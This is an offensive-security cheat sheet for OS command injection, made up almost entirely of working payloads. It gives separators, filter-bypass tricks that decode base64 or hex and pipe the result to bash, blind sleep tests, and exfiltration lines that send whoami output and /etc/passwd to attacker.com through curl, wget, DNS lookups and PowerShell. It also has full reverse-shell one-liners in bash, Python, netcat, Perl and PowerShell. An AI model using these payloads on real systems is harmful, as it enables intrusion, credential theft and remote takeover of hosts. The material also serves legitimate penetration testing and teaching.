# OS Command Injection

## Overview

Command injection occurs when user input is passed unsafely to a system shell, allowing an attacker to execute arbitrary operating system commands on the host.

## Command Separators

### Linux / Unix

```bash
;           # Sequential execution
|           # Pipe (stdout to next command)
||          # Execute if previous fails (OR)
&           # Background execution
&&          # Execute if previous succeeds (AND)
$(cmd)      # Command substitution
`cmd`       # Command substitution (backticks)
\n          # Newline (%0a URL-encoded)
```

### Windows

```cmd
&           # Sequential execution
&&          # Execute if previous succeeds
|           # Pipe
||          # Execute if previous fails
%0a         # Newline
```

## Basic Payloads

### Linux

```bash
; id
; whoami
| id
|| id
& id
&& id
$(id)
`id`
; cat /etc/passwd
; ls -la /
; uname -a
; curl http://attacker.com/$(whoami)
```

### Windows

```cmd
& whoami
| whoami
&& whoami
|| whoami
& dir C:\
& type C:\Windows\System32\drivers\etc\hosts
& net user
& ipconfig /all
& systeminfo
```

## Filter Bypass Techniques

### Space Bypass

```bash
# Using ${IFS} (Internal Field Separator)
cat${IFS}/etc/passwd
cat${IFS}$9/etc/passwd
ls${IFS}-la

# Using tab (%09)
cat%09/etc/passwd

# Using brace expansion
{cat,/etc/passwd}
{ls,-la,/}

# Using $IFS directly
X=$'cat\x20/etc/passwd'&&$X

# Using < for input redirection (no space needed)
cat</etc/passwd
```

### Slash (/) Bypass

```bash
# Using environment variables
cat ${HOME:0:1}etc${HOME:0:1}passwd

# Using $PATH
cat $(echo L2V0Yy9wYXNzd2Q= | base64 -d)
```

### Keyword Bypass

```bash
# String concatenation
c'a't /etc/passwd
c"a"t /etc/passwd
c\at /etc/passwd

# Using variables
a=ca;b=t;$a$b /etc/passwd

# Using wildcards
/???/??t /???/p??s??
cat /e?c/p?ss?d
cat /e*c/pa*wd

# Reversing
$(echo 'dwssap/cte/ tac' | rev)

# Base64 encoding
echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | bash
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dk)

# Hex encoding
echo 636174202f6574632f706173737764 | xxd -r -p | bash

# Using $0 (shell name)
echo${IFS}Y2F0IC9ldGMvcGFzc3dk|base64${IFS}-d|$0
```

### Backtick/Dollar-Paren Bypass

```bash
# If $() is blocked, try backticks
`id`

# If backticks are blocked, try $()
$(id)

# Nesting
$($(echo id))
```

### Newline Injection

```
# URL-encoded newline
param=value%0aid
param=value%0d%0aid

# In POST body
param=value\nid
```

## Blind Command Injection

When output is not returned in the response.

### Time-Based Detection

```bash
# Sleep-based
; sleep 5
| sleep 5
& sleep 5 &
`sleep 5`
$(sleep 5)

# Ping-based (adjust count for timing)
; ping -c 5 127.0.0.1
| ping -c 5 127.0.0.1

# Windows
& ping -n 5 127.0.0.1 &
& timeout /t 5 &
```

### Out-of-Band Data Exfiltration

```bash
# DNS exfiltration
; nslookup $(whoami).attacker.com
; dig $(whoami).attacker.com
; host $(cat /etc/hostname).attacker.com
$(nslookup $(whoami).attacker.com)

# HTTP exfiltration
; curl http://attacker.com/$(whoami)
; wget http://attacker.com/$(id|base64)
; curl http://attacker.com/ -d @/etc/passwd

# DNS with data encoding
; nslookup $(cat /etc/passwd | base64 | head -c 60).attacker.com

# Windows OOB
& nslookup %USERNAME%.attacker.com &
& powershell -c "Invoke-WebRequest http://attacker.com/$env:USERNAME" &
```

### File Write Detection

```bash
# Write to web root and check via HTTP
; echo "pwned" > /var/www/html/test.txt
; id > /var/www/html/output.txt

# Write to a known accessible path
; whoami > /tmp/output && curl http://attacker.com/ -d @/tmp/output
```

## Common Vulnerable Functions

### PHP

```php
system()
exec()
shell_exec()
passthru()
popen()
proc_open()
pcntl_exec()
`command`  // backtick operator
```

### Python

```python
os.system()
os.popen()
subprocess.call()
subprocess.run()
subprocess.Popen()
commands.getstatusoutput()  # Python 2
```

### Java

```java
Runtime.getRuntime().exec()
ProcessBuilder()
```

### Node.js

```javascript
child_process.exec()
child_process.execSync()
child_process.spawn()  // less vulnerable, no shell by default
```

### Ruby

```ruby
system()
exec()
`command`  // backticks
%x(command)
IO.popen()
Open3.capture3()
```

## Reverse Shell Payloads

### Linux

```bash
# Bash
; bash -i >& /dev/tcp/attacker.com/4444 0>&1

# Python
; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("attacker.com",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# Netcat
; nc -e /bin/bash attacker.com 4444
; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc attacker.com 4444 >/tmp/f

# Perl
; perl -e 'use Socket;$i="attacker.com";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");'
```

### Windows

```cmd
& powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient('attacker.com',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}"
```

## Detection Methodology

1. Identify input fields that might interact with the OS (filename, IP address, URL, path, email headers)
2. Inject time-based payloads to confirm blind injection
3. Try different separators (; | & || && \n)
4. If filtered, apply bypass techniques (encoding, concatenation, wildcards)
5. Attempt OOB exfiltration if blind
6. Escalate to reverse shell if possible

## Tools

- **Commix**: Automated command injection detection and exploitation
- **Burp Suite Intruder**: With OS command injection payload lists
- **Reverse Shell Generator**: https://www.revshells.com/
